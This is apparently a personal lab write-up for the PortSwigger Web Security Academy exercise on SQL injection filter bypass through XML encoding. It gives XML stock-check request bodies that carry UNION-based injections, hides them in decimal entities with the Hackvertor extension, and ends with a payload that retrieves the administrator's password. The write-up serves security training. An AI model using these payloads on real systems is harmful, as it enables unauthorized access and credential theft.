---
title: "SQL Injection Filter Bypass with XML Encoding | PortSwigger"
description: >-
  SQL Injection Filter Bypass with XML Encoding notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SQL Injection Filter Bypass with XML Encoding

### SQL Injection with Filter Bypass via XML Encoding

{% embed URL="https://portswigger.net/web-security/SQL-injection/lab-SQL-injection-with-filter-bypass-via-XML-encoding" %}

This lab contains an SQL injection vulnerability in the stock verification feature. The results of the request are returned in the application response; So we can use a `UNION` attack to recover data from other tables. /
The database contains a `users` table containing the user names and passwords of registered users. To solve the lab, perform a SQL injection attack to retrieve admin user IDs, then log in to its account.

Provided examples:

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>2</productId>
  <storeId>2 union select 1</storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{32FB8608-C2D3-4A07-9E99-943CEF22E474}.png" alt=""><figcaption></figcaption></figure>

* Hackvertor extension — decimal entities

<figure><img src="../../.gitbook/assets/{41215D91-8A2E-4FFF-894D-C1C511F408A8}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>2</productId>
  <storeId><@dec_entities>2 union select 1</@dec_entities></storeId>
</stockCheck>

<@dec_entities>
2 union select password from users where username='administrator'
</@dec_entities>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{27FBB3CC-A538-422C-B9F9-475B42F32210}.png" alt=""><figcaption></figcaption></figure>
